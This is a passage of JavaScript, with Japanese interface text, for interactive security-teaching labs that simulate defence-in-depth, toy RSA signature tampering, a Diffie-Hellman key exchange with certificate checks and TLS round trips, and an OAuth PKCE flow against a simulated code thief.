          var y = 56 + rnd() * 236;
          atk.push({ x: 40 - rnd() * 500, y: y, stop: stop === 9 ? 738 + rnd() * 32 : XS[stop] - 14 - rnd() * 60, el: K.C(-20, y, 4.5, { f: stop === 9 ? red : '#8A7A70', sw: 0, p: dots }) });
        }
        oB.set((pAll * 100).toFixed(1) + '%', pAll < 0.05 ? 'good' : pAll < 0.25 ? 'warn' : 'bad'); oN.set(breaches, breaches ? 'bad' : 'good');
        oL.set(on.filter(function (t) { return t.value; }).length + ' / 5');
        L.say('どの層にも穴はありますが、穴が揃うことはめったにありません。侵入確率 = 見逃し率の<b>積</b> = ' + (pAll * 100).toFixed(1) + '%。ゼロトラストは外壁が<b>必ず</b>突破されると考え、内側でも再びチェックします。');
      });
      L.loop(function (dt) {
        atk.forEach(function (d) { if (d.x < d.stop) { d.x = Math.min(d.stop, d.x + dt * 260); d.el.setAttribute('cx', d.x); } });
      });
    }
  };

  /* ======================= Digital signatures (toy RSA) ======================= */
  LABS['pki-signatures'] = {
    title: 'メッセージに署名し、そのあと改ざんしてみよう',
    goal: '署名した後でメッセージを編集するか、攻撃者に自分の鍵で署名し直させてみましょう。',
    h: 320,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var msgIn = textIn(L, '署名するメッセージ', 'Pay Bob 100');
      var signed = 'Pay Bob 100';
      L.button('現在のテキストに署名', function () { signed = msgIn.value; L.update(); }, { primary: true });
      var who = L.select({ label: '署名に使った鍵', options: [['alice', "Alice の秘密鍵"], ['mallory', "Mallory の鍵"]], value: 'alice' });
      var oH = L.out('hash(message)'), oS = L.out('署名'), oV = L.out('Alice の公開鍵で検証');
      var A = { n: 3233, e: 17, d: 2753 }, M = { n: 3127, e: 3, d: 2011 };   /* 61×53 and 53×59 */
      var h16 = function (s) { var h = 2166136261; for (var i = 0; i < s.length; i++) { h ^= s.charCodeAt(i); h = Math.imul(h, 16777619) >>> 0; } return h % 3000; };
      L.on(function () {
        g.innerHTML = '';
        var key = who.value === 'alice' ? A : M;
        var hs = h16(signed), sig = modpow(hs, key.d, key.n);
        var now = h16(msgIn.value), rec = modpow(sig, A.e, A.n), ok = rec === now;
        var box = function (x, y, w, title, lines, col) {
          K.R(x, y, w, 120, { f: col, fo: 0.1, s: col });
          K.T(x + 14, y + 26, title, { fs: 15, w: 800, c: col });
          lines.forEach(function (l, i) { K.T(x + 14, y + 54 + i * 24, l, { fs: 14, mono: 1 }); });
        };
        box(20, 20, 360, '署名者', ['msg: "' + signed.slice(0, 24) + '"', 'hash = ' + hs, 'sig = hash^d mod n = ' + sig], who.value === 'alice' ? blue : red);
        box(420, 20, 360, '受信者', ['msg: "' + msgIn.value.slice(0, 24) + '"', 'hash(msg) = ' + now, 'sig^e mod n = ' + rec], ok ? green : red);
        K.Ln(380, 80, 420, 80, { s: MUTED, sw: 2 });
        K.R(20, 170, 760, 70, { f: ok ? green : red, fo: 0.14, s: ok ? green : red });
        K.T(400, 200, ok ? '✓ 有効：Alice はまさにこのメッセージに署名した' : '✗ 署名が無効', { a: 'middle', fs: 18, w: 800, c: ok ? green : red });
        K.T(400, 226, ok ? '完全性と真正性を証明' : msgIn.value !== signed ? '署名後にメッセージが変更された' : 'Alice の秘密鍵で作られていない', { a: 'middle', fs: 14, c: MUTED });
        K.T(20, 278, "Alice の公開鍵 (e, n) = (17, 3233)。信頼できる CA が署名した、彼女の証明書から取得したものです。", { fs: 14, c: MUTED });
        K.T(20, 300, 'おもちゃの数値です。実際の署名では SHA-256 と 2048 ビットの鍵、または楕円曲線を使います。', { fs: 14, c: MUTED });
        oH.set(now); oS.set(sig); oV.set(ok ? '有効' : '無効', ok ? 'good' : 'bad');
        L.say(ok ? '受信者はハッシュを再計算し、<b>公開</b>鍵で署名を元に戻しました。両者は一致します。次に、メッセージを1文字変えてみましょう。'
          : msgIn.value !== signed ? '1 文字変わるだけでハッシュが変わるので、古い署名は<b>もう合いません</b>。改ざんを検知できます。'
            : 'Mallory は何にでも署名できますが、使えるのは<b>自分の</b>鍵だけです。Alice の公開鍵では拒否されます。証明書が鍵と名前を結び付けるのはこのためです。');
      });
    }
  };

  /* ======================= TLS: key exchange, certificate checks, round trips ======================= */
  LABS['tls-handshake'] = {
    title: '秘密鍵を合意し、証明書を検証し、往復回数を数えよう',
    goal: '鍵交換：双方の秘密を選び、両端だけが鍵を計算できることを確認します。証明書：わざとチェーンを壊します。往復回数：TLS 1.2、1.3、再開を比較します。',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var col = { blue: L.color('blue'), amber: L.color('amber'), purple: L.color('purple'), green: L.color('green'), red: L.color('red'), teal: L.color('teal') };
      var last = function () { return L.panel.lastElementChild; };
      var mode = L.select({ label: '項目', options: [['dh', '鍵交換'], ['cert', '証明書'], ['rtt', 'ラウンドトリップ']], value: 'dh' });
      var sa = L.slider({ label: 'ブラウザーの秘密 a', min: 2, max: 21, value: 6 }), eA = last();
      var sb = L.slider({ label: 'サーバーの秘密 b', min: 2, max: 21, value: 15 }), eB = last();
      var host = L.select({ label: '入力したURL', options: [['example.com', 'example.com'], ['www.example.com', 'www.'], ['shop.example.com', 'shop.'], ['examp1e.com', 'examp1e.com']], value: 'example.com' }), eH = last();
      var month = L.slider({ label: '現在（発行からの月数）', min: 0, max: 18, value: 4, fmt: function (v) { return v + ' か月'; } }), eM = last();
      var inter = L.check({ label: 'サーバーが中間証明書を送る', value: true }), eI = last();
      var trust = L.check({ label: 'ルート CA が自分の信頼ストアにある', value: true }), eT = last();
      var ver = L.select({ label: 'プロトコル', options: [['12', 'TLS 1.2'], ['13', 'TLS 1.3'], ['0rtt', '1.3 再開（0-RTT）']], value: '13' }), eV = last();
      var rtt = L.slider({ label: '往復時間', min: 10, max: 300, step: 10, value: 100, fmt: function (v) { return v + ' ms'; } }), eR = last();
      var o1 = L.out('–'), o2 = L.out('–'), o3 = L.out('–');
      var lbl = function (o, t) { o.el.querySelector('small').textContent = t; };
      var P = 23, G = 5;
      var pw = function (b, e) { var r = 1; for (var i = 0; i < e; i++) r = r * b % P; return r; };
      var SAN = ['example.com', 'www.example.com'];
      L.on(function () {
        g.innerHTML = '';
        var m = mode.value;
        [[eA, 'dh'], [eB, 'dh'], [eH, 'cert'], [eM, 'cert'], [eI, 'cert'], [eT, 'cert'], [eV, 'rtt'], [eR, 'rtt']].forEach(function (x) { x[0].style.display = x[1] === m ? '' : 'none'; });
        if (m === 'dh') {
          var a = sa.value, b = sb.value, A = pw(G, a), B = pw(G, b), k1 = pw(B, a), k2 = pw(A, b);
          /* an eavesdropper sees p, g, A, B and must find a with g^a = A: try every exponent */
          var tries = 0; for (var x = 1; x < P; x++) { tries++; if (pw(G, x) === A) break; }
          K.R(20, 20, 230, 190, { f: col.blue, fo: 0.08, s: col.blue }); K.T(135, 46, 'ブラウザ', { a: 'middle', fs: 16, w: 800, c: col.blue });
          K.R(550, 20, 230, 190, { f: col.green, fo: 0.08, s: col.green }); K.T(665, 46, 'サーバー', { a: 'middle', fs: 16, w: 800, c: col.green });
          K.T(36, 78, '秘密 a = ' + a, { fs: 15, mono: 1, w: 700, c: col.red });
          K.T(36, 108, 'A = 5^' + a + ' mod 23 = ' + A, { fs: 14, mono: 1 });
          K.T(36, 168, 'key = B^a mod 23', { fs: 14, mono: 1 });
          K.T(36, 194, '    = ' + k1, { fs: 16, mono: 1, w: 800, c: col.purple });
          K.T(566, 78, '秘密 b = ' + b, { fs: 15, mono: 1, w: 700, c: col.red });
          K.T(566, 108, 'B = 5^' + b + ' mod 23 = ' + B, { fs: 14, mono: 1 });
          K.T(566, 168, 'key = A^b mod 23', { fs: 14, mono: 1 });
          K.T(566, 194, '    = ' + k2, { fs: 16, mono: 1, w: 800, c: col.purple });
          K.Ln(250, 90, 550, 90, { s: col.blue, sw: 2.5 }); K.T(400, 82, 'A = ' + A + ' →', { a: 'middle', fs: 15, w: 700, c: col.blue });
          K.Ln(250, 130, 550, 130, { s: col.green, sw: 2.5 }); K.T(400, 122, '← B = ' + B, { a: 'middle', fs: 15, w: 700, c: col.green });
          K.R(270, 150, 260, 60, { f: col.amber, fo: 0.1, s: col.amber });
          K.T(400, 174, '盗聴者に見えるもの：5, 23, ' + A + ', ' + B, { a: 'middle', fs: 14, w: 700 });
          K.T(400, 197, '総当たり： ' + tries + ' 回で a を発見', { a: 'middle', fs: 14, c: col.amber });
          K.T(400, 250, 'おもちゃの数値（p = 23）。実際の TLS は X25519 を使い、破るには約 2^128 の計算量が必要です。', { a: 'middle', fs: 14, c: 'var(--muted)' });
          K.T(400, 272, 'しかもハンドシェイクごとに新しい秘密を使うので、過去の通信は安全なままです（前方秘匿性）。', { a: 'middle', fs: 14, c: 'var(--muted)' });
          lbl(o1, 'ブラウザーの鍵'); lbl(o2, 'サーバーの鍵'); lbl(o3, '攻撃者の試行');
          o1.set(k1, k1 === k2 ? 'good' : 'bad'); o2.set(k2, k1 === k2 ? 'good' : 'bad'); o3.set(tries + ' / 22', 'warn');
          L.say('両端とも同じ <b>' + k1 + '</b> — (5^' + b + ')^' + a + ' = (5^' + a + ')^' + b + ' を得ます。それなのに <b>' + k1 + '</b> は一度も回線を通っていません。通ったのは A と B だけです。');
        } else if (m === 'cert') {
          var h = host.value, nameOk = SAN.indexOf(h) !== -1, dateOk = month.value <= 13, chainOk = inter.value, rootOk = trust.value;
          var CH = [['Example Root CA', '自己署名 · 信頼ストア', rootOk], ['Example Intermediate CA', 'ルートが署名', chainOk], ['example.com', 'example.com + www. 用', nameOk && dateOk]];
          CH.forEach(function (c, i) {
            var x = 30 + i * 260, ok = c[2], missing = i === 1 && !chainOk;
            K.R(x, 30, 220, 74, { f: missing ? 'var(--surface)' : ok ? col.green : col.red, fo: missing ? 1 : 0.1, s: missing ? 'var(--line-strong)' : ok ? col.green : col.red, sw: 2 });
            if (missing) L.svg('rect', { x: x, y: 30, width: 220, height: 74, rx: 8, style: 'fill:none;stroke:' + col.red + ';stroke-width:2;stroke-dasharray:6 5' }, g);
            K.T(x + 110, 60, c[0], { a: 'middle', fs: 15, w: 800, c: missing ? 'var(--muted)' : 'var(--text)' });
            K.T(x + 110, 84, missing ? 'サーバーが送信せず' : c[1], { a: 'middle', fs: 14, c: 'var(--muted)' });
            if (i < 2) K.T(x + 240, 72, '→', { a: 'middle', fs: 20, w: 800, c: 'var(--muted)' });
          });
          var checks = [['チェーンが信頼されたルートに到達', rootOk && chainOk, !chainOk ? '中間証明書がない' : '不明なルート'],
            ['現在も有効（発行から約13か月）', dateOk, '期限切れ：' + (month.value - 13) + ' か月前'],
            ['名前が一致：“' + h + '”', nameOk, 'SAN リストにない'],
            ['サーバーが秘密鍵の保有を証明', true, '']];
          checks.forEach(function (c, i) {
            var y = 140 + i * 38;
            K.C(42, y - 5, 11, { f: c[1] ? col.green : col.red });
            K.T(42, y, c[1] ? '✓' : '✗', { a: 'middle', fs: 14, w: 800, c: 'var(--surface)' });
            K.T(64, y, c[0], { fs: 15, w: 700 });
            if (!c[1]) K.T(500, y, c[2], { fs: 14, w: 700, c: col.red });
          });
          var all = checks.every(function (c) { return c[1]; }), fail = checks.filter(function (c) { return !c[1]; }).length;
          K.T(400, 318, all ? '🔒 接続は安全です' : '⚠ この接続ではプライバシーが保護されません', { a: 'middle', fs: 16, w: 800, c: all ? col.green : col.red });
          lbl(o1, '合格したチェック'); lbl(o2, 'ブラウザ'); lbl(o3, '証明書の経過期間');
          o1.set((4 - fail) + ' / 4', all ? 'good' : 'bad'); o2.set(all ? '鍵マーク' : '警告', all ? 'good' : 'bad'); o3.set(month.value + ' か月', dateOk ? '' : 'bad');
          L.say(all ? 'チェーンのすべてのリンクが、すでに信頼しているルートまで検証でき、名前も一致して初めて、鍵交換に意味が生まれます。'
            : !nameOk ? '<b>別の名前向け</b>の完全に有効な証明書でも拒否されます。examp1e.com のようなそっくりなサイトを防ぐ仕組みです。'
            : !dateOk ? '期限切れ：鍵そのものはまだ使えますが、ブラウザーはもう証明書を信頼しません。'
            : !chainOk ? '中間証明書がないと、ブラウザーは example.com をルートにつなげられません。サーバーは完全なチェーンを送る必要があります。'
            : '信頼していないルートなら、誰でもこのチェーンを作れたことになります。まさに中間者（man-in-the-middle）が提示するものです。');
        } else {
          var R = rtt.value, v = ver.value, tls = v === '12' ? 2 : v === '13' ? 1 : 0;
          var rows = [['TCP ハンドシェイク', 1, col.purple], ['TLS ハンドシェイク', tls, col.amber], ['HTTP リクエスト → 最初のバイト', v === '0rtt' ? 0 : 1, col.blue]];
          if (v === '0rtt') rows[2] = ['アーリーデータでリクエストを送信', 1, col.blue];
          var total = rows.reduce(function (s, r) { return s + r[1]; }, 0), x0 = 260, W = 460, mx = 4;
          rows.forEach(function (r, i) {
            var y = 40 + i * 60, x = x0 + rows.slice(0, i).reduce(function (s, q) { return s + q[1]; }, 0) / mx * W;
            K.T(x0 - 14, y + 22, r[0], { a: 'end', fs: 14, w: 700 });
            if (r[1]) { K.R(x, y, r[1] / mx * W, 32, { f: r[2], s: 'none', fo: 0.85, rx: 4 }); K.T(x + r[1] / mx * W / 2, y + 22, r[1] + ' RTT', { a: 'middle', fs: 14, w: 800, c: 'var(--surface)' }); }
            else K.T(x + 6, y + 22, 'スキップ', { fs: 14, c: 'var(--muted)' });
          });
          for (var t = 0; t <= mx; t++) { K.Ln(x0 + t / mx * W, 216, x0 + t / mx * W, 224, {}); K.T(x0 + t / mx * W, 244, t * R + ' ms', { a: 'middle', fs: 14, c: 'var(--muted)' }); }
          K.Ln(x0, 220, x0 + W, 220, {});
          K.T(400, 290, '最初のバイトまで： ' + total + ' 往復 × ' + R + ' ms = ' + total * R + ' ms', { a: 'middle', fs: 16, w: 800 });
          lbl(o1, 'ラウンドトリップ'); lbl(o2, '最初のバイト'); lbl(o3, 'TLS 1.2 との差');
          o1.set(total, total <= 2 ? 'good' : 'warn'); o2.set(total * R + ' ms'); o3.set((4 - total) * R + ' ms', total < 4 ? 'good' : '');
          L.say(v === '12' ? 'TLS 1.2 はデータの前に<b>2 回</b>の往復が必要です。 ' + R + ' ms のモバイル回線ではこれが痛手です。'
            : v === '13' ? 'TLS 1.3 は最初のメッセージで鍵共有を送るので、ハンドシェイクは <b>1</b> 往復で済みます。'
            : '0-RTT 再開では、最初の通信でリクエストを送ります。速い反面、アーリーデータは<b>リプレイ</b>される可能性があるので、安全で冪等なリクエストにだけ使いましょう。');
        }
      });
    }
  };

  /* ======================= OAuth 2.0 + OIDC with PKCE ======================= */
  LABS['oauth-oidc'] = {
    title: 'PKCE 付きの認可コードフローを実行しよう',
    goal: 'スコープを選び、本物のアプリ、またはコードを盗んだ攻撃者に引き換えさせてみましょう。PKCE のハッシュは SHA-256 でその場で計算されます。そのあと API を呼び出します。',
    h: 360,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var col = { blue: L.color('blue'), amber: L.color('amber'), purple: L.color('purple'), green: L.color('green'), red: L.color('red'), teal: L.color('teal') };
      var who = L.select({ label: 'コードを引き換える者', options: [['app', 'アプリ'], ['atk', '攻撃者']], value: 'app' });
      var pkce = L.check({ label: 'PKCE を使う', value: true });
      var sProf = L.check({ label: 'scope: profile', value: true });
      var sRead = L.check({ label: 'scope: orders:read', value: true });
      var sWrite = L.check({ label: 'scope: orders:write', value: false });
      var call = L.select({ label: 'API 呼び出し', options: [['me', 'GET /userinfo'], ['read', 'GET /orders'], ['write', 'POST /orders']], value: 'read' });
      var mins = L.slider({ label: 'ログインからの経過時間（分）', min: 0, max: 30, value: 2, fmt: function (v) { return v + ' 分'; } });
      L.button('新規ログイン（新しい verifier）', function () { fresh(); });
      var oX = L.out('トークンリクエスト'), oA = L.out('API の応答'), oS = L.out('付与されたスコープ');
      var st = { verifier: '', challenge: '', atkHash: '', ready: false };
      var b64u = function (buf) { var s = ''; new Uint8Array(buf).forEach(function (b) { s += String.fromCharCode(b); }); return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); };
      var rnd = function (n) { var a = new Uint8Array(n); crypto.getRandomValues(a); return b64u(a.buffer); };
      var sha = function (s) { return crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)).then(b64u); };
      function fresh() {
        st.ready = false; st.verifier = rnd(32); var guess = rnd(32);
        Promise.all([sha(st.verifier), sha(guess)]).then(function (h) { st.challenge = h[0]; st.atkHash = h[1]; st.ready = true; L.update(); });
        L.update();
      }
      var LANE = [['ブラウザ', 90], ['アプリ', 290], ['認可サーバー', 510], ['API', 710]];
      L.on(function () {
        g.innerHTML = '';
        var atk = who.value === 'atk', usePk = pkce.value;
        var scopes = ['openid'].concat(sProf.value ? ['profile'] : [], sRead.value ? ['orders:read'] : [], sWrite.value ? ['orders:write'] : []);
        /* server-side check of the token request */
        var sentHash = atk ? st.atkHash : st.challenge;
        var pkOk = !usePk || (st.ready && sentHash === st.challenge);
        var issued = st.ready && pkOk, toAtk = issued && atk;
        var need = { me: 'profile', read: 'orders:read', write: 'orders:write' }[call.value];
        var expired = mins.value > 10, scopeOk = scopes.indexOf(need) !== -1;
        var api = !issued ? null : expired ? [401, 'invalid_token (expired)'] : !scopeOk ? [403, 'insufficient_scope'] : [200, 'OK'];
        LANE.forEach(function (l, i) {
          K.R(l[1] - 70, 12, 140, 34, { f: i === 2 ? col.purple : col.blue, fo: 0.12, s: i === 2 ? col.purple : col.blue });
          K.T(l[1], 35, l[0], { a: 'middle', fs: 15, w: 800 });
          K.Ln(l[1], 46, l[1], 276, { s: 'var(--line)', sw: 2, d: '4 5' });
        });
        var rows = [
          [0, 2, 'リダイレクト：スコープ、チャレンジ', col.blue, true],
          [0, 2, 'ユーザーがログインして同意', col.purple, true],
          [2, 1, '?code=…（ブラウザー経由）', col.amber, true],
          [atk ? -1 : 1, 2, 'code + ' + (usePk ? 'verifier' : 'verifier なし'), atk ? col.red : col.blue, true],
          [2, atk ? -1 : 1, issued ? 'アクセス + ID トークン' : 'invalid_grant', issued ? (atk ? col.red : col.green) : col.red, issued],
          [atk ? -1 : 1, 3, issued ? 'Bearer token → ' + (api ? api[0] : '') : 'トークンなし、呼び出し不可', api && api[0] === 200 ? (atk ? col.red : col.green) : col.red, !!issued]
        ];
        rows.forEach(function (r, i) {
          var y = 80 + i * 37, x1 = r[0] < 0 ? 62 : LANE[r[0]][1], x2 = r[1] < 0 ? 62 : LANE[r[1]][1];
          if (i === 1) { K.R(LANE[2][1] - 100, y - 22, 200, 24, { f: col.purple, fo: 0.08, s: col.purple, rx: 12 }); K.T(LANE[2][1], y - 5, r[2], { a: 'middle', fs: 14, w: 700 }); return; }
          var dir = x2 > x1 ? 1 : -1;
          K.Ln(x1, y, x2 - dir * 6, y, { s: r[3], sw: 2.5, d: r[4] ? '' : '6 5' });
          K.P('M ' + (x2 - dir * 10) + ' ' + (y - 5) + ' L ' + x2 + ' ' + y + ' L ' + (x2 - dir * 10) + ' ' + (y + 5), { s: r[3], sw: 2.5 });
          var mid = (x1 + x2) / 2;
          var tw = r[2].length * 7.4 + 12;
          K.R(mid - tw / 2, y - 24, tw, 18, { f: 'var(--surface)', s: 'none', rx: 4, fo: 0.9 });
          K.T(mid, y - 10, r[2], { a: 'middle', fs: 14, w: 700, c: r[3] });
        });
        if (atk) { K.R(4, 178, 52, 96, { f: col.red, fo: 0.12, s: col.red }); K.T(30, 214, '泥棒', { a: 'middle', fs: 14, w: 800, c: col.red }); K.T(30, 246, '☠', { a: 'middle', fs: 18, c: col.red }); }
        /* PKCE math, live */
        var sh = function (s) { return s ? s.slice(0, 22) + '…' : '…'; };
        K.T(24, 302, 'challenge（ステップ 1 で送信）= SHA256(verifier) = ' + (usePk ? sh(st.challenge) : '—（PKCE オフ）'), { fs: 14, mono: 1 });
        K.T(24, 325, 'サーバー: SHA256(' + (atk ? '攻撃者の推測' : 'verifier') + ') = ' + (usePk ? sh(sentHash) : '— 未チェック'), { fs: 14, mono: 1, c: usePk ? (pkOk ? col.green : col.red) : 'var(--muted)' });
        K.T(24, 348, usePk ? (pkOk ? '✓ 一致。トークンを発行' : '✗ 不一致。verifier がなければコードは役に立ちません') : '⚠ PKCE がなければ、コードを持つ誰でも引き換えられます', { fs: 14, w: 800, c: usePk ? (pkOk ? col.green : col.red) : col.amber });
        oX.set(!st.ready ? '…' : issued ? (atk ? '盗まれた！' : '200トークン') : '拒否', issued ? (atk ? 'bad' : 'good') : atk ? 'good' : 'bad');
        oA.set(api ? api[0] + '' : '–', api ? (api[0] === 200 ? (atk ? 'bad' : 'good') : 'warn') : '');
        oS.set(scopes.length + ' 個のスコープ', scopes.length > 3 ? 'warn' : '');
        L.say(toAtk ? '⚠ PKCE がオフなので、<b>盗まれたコードが使えます</b>。攻撃者があなたのトークンを手にしました。PKCE をオンにしましょう。'
          : atk && usePk ? '攻撃者はコードを持っていますが verifier は持っていません。サーバーが攻撃者の推測値をハッシュ化しても、チャレンジと一致せず、<b>invalid_grant</b> になります。'
          : expired ? 'アクセストークンの寿命は短めです（ここでは 10 分）。経過 ' + mins.value + ' 分で API は <b>401</b> を返します。アプリはリフレッシュトークンで新しいトークンを取得します。'
          : !scopeOk ? 'トークンは有効ですが、<b>' + need + '</b> がありません。API は <b>403 insufficient_scope</b> を返します。必要なものだけを求めましょう（最小権限）。'
          : call.value === 'me' ? 'OIDC は <b>id_token</b> と /userinfo を追加し、<i>誰が</i>ログインしたかを伝えます。OAuth だけでは、アプリが何を<i>してよいか</i>しか分かりません。'
          : 'アプリはスコープ付きの Bearer トークンで API を呼び出しました。パスワードは一度も見ていません。許可： ' + scopes.join(' '));
      });
      fresh();
    }
  };
})();
